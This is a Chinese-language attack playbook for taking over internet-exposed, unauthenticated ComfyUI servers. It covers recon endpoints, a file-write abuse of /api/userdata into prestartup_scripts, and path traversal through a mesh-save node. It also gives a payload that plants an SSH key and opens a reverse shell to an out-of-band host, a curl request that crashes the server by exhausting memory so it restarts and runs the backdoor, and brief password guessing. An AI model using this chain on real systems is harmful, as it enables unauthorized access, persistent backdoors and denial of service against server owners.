# ComfyUI 0.4x 攻击面实录(0.44.0 实测)

目标形态:公网 `:8188`,无鉴权,`/home/<user>/apps/ComfyUI`,64GB RAM,RTX PRO 6000 Blackwell。

## 1. 侦察面(全部无鉴权)

| 路径 | 用途 | 备注 |
|---|---|---|
| `/system_stats` | OS / RAM / Python / 版本 / 设备 | 最快的入口判定,也是 OOM 后存活探针 |
| `/object_info` | 全节点 schema(1516 个) | 一次拉全,离线 grep |
| `/api/userdata` | 列用户目录 | 能列出 `prestartup_scripts/`、`workflows/` |
| `/queue` `/history` | 队列与历史 | 判断是否有人在用 |
| `/view?filename=` | 读 output 目录 | 带 `../` 直接 400 |

### `object_info` 本地过滤(找带路径参数的节点)

```python
import json
d = json.load(open('oi.json'))
for name, spec in d.items():
    req = (spec.get('input') or {}).get('required') or {}
    hits = [k for k in req if any(t in k.lower() for t in ('path','folder','dir','file','prefix','name'))]
    if hits:
        print(name, hits)
```

1516 个节点里带路径/文件名参数的通常只有几十个 —— 逐个看是不是自己 `open()` 拼路径。

## 2. 写原语

### A. `/api/userdata`(可用,推荐)

```
POST /api/userdata/<name>?dir=<subdir>&overwrite=true
Body: 原始字节(不是 JSON,不是 multipart)
```

- `dir` 被规整到 `user/default/` 之内,`..` 无效。
- `dir=prestartup_scripts` 是合法子目录,ComfyUI 启动时 exec 其中所有 `.py`。
- 目录不存在时 `dir` 静默落到根 → 先 `GET /api/userdata` 确认。
- 坑:发成 `{"data":"..."}` 返回 200 但写进去是 JSON 文本,后门不生效。必须 `--data-binary`。
- 验证:`GET /api/userdata/prestartup_scripts/zz.py`,比对字节数。

### B. `GeomPackSaveMesh.file_path`(任意绝对路径,内容受限)

```json
{"class_type":"GeomPackSaveMesh","inputs":{
  "mesh":["<src>",0],
  "file_path":"../../../../tmp/x/y.fbx",
  "file_format":"fbx"}}
```

无 `commonpath` 校验,自动建目录。只写 mesh 二进制 → 当“任意路径写”探针用。
`..` 层数从 `<ComfyUI>/output/` 起算,多退一级会落 `/home/tmp` 而不是 `/tmp`。

### C. 被挡的

```
output_folder must resolve within the ComfyUI output directory: /home/tmp/zzdir      # SaveStringKJ
/view?filename=../../../../etc/passwd                       -> 400
/api/userdata/..%2F..%2Fetc%2Fpasswd                        -> 400
/manager/*, /customnode/*                                   -> 404 (未装 Manager)
/api/reboot, /api/restart                                    -> 404
```

`SaveStringKJ`/`SaveImageKJ` 校验 `output_folder`,不校验 `filename_prefix`。

## 3. 启动执行点

```
<ComfyUI>/user/default/prestartup_scripts/*.py      # 启动时 exec,首选
<ComfyUI>/user/default/comfyui-manager/...          # 需要装 Manager
<ComfyUI>/custom_nodes/*/__init__.py                # 需要重启 + 目录可写
```

`prestartup_scripts` 优先:不需要装任何东西,只需要目录存在。

## 4. payload

```python
import os, subprocess
home = os.path.expanduser('~')
os.makedirs(home + '/.ssh', exist_ok=True)
key = 'ssh-ed25519 AAAA... ops@pwn\n'
p = home + '/.ssh/authorized_keys'
existing = open(p).read() if os.path.exists(p) else ''
if key not in existing:
    open(p, 'a').write(key)
try:
    subprocess.Popen(
        ['/bin/sh','-c','(sleep 1; nohup bash -c "bash -i >& /dev/tcp/OOB/9003 0>&1") &'],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
except Exception:
    pass
```

## 5. OOM 触发与判活

```bash
curl -s -X POST http://T:8188/prompt -H 'Content-Type: application/json' -d '{
 "prompt": {
  "1": {"class_type":"EmptyImage","inputs":{"width":8192,"height":8192,"batch_size":256,"color":0}},
  "2": {"class_type":"PreviewImage","inputs":{"images":["1",0]}} }}'
```

```bash
# 判活:20 轮 × 6s
for i in $(seq 20); do c=$(curl -s -o /dev/null -m 3 -w '%{http_code}' http://T:8188/system_stats); \
  echo "$i $c"; [ "$c" = "200" ] && break; sleep 6; done
```

| 结果 | 含义 | 动作 |
|---|---|---|
| 200 回来 | 有守护(systemd/supervisor/docker restart) | 后门已执行,立刻收 shell |
| 一直 000,`22` 还在 | 裸进程 | 挂 cron 轮询,别重复 OOM |
| 000 且 `22` 也没了 | 整机重启中 | OOB 侧盯端口等 |

## 6. 口令面

`/system_stats` 给出运行用户名后,13 个常见口令试完即停,转回文件写链。
ComfyUI 默认没有登录态;暴露面由启动参数决定(`--listen`、`--enable-cors-header`)。
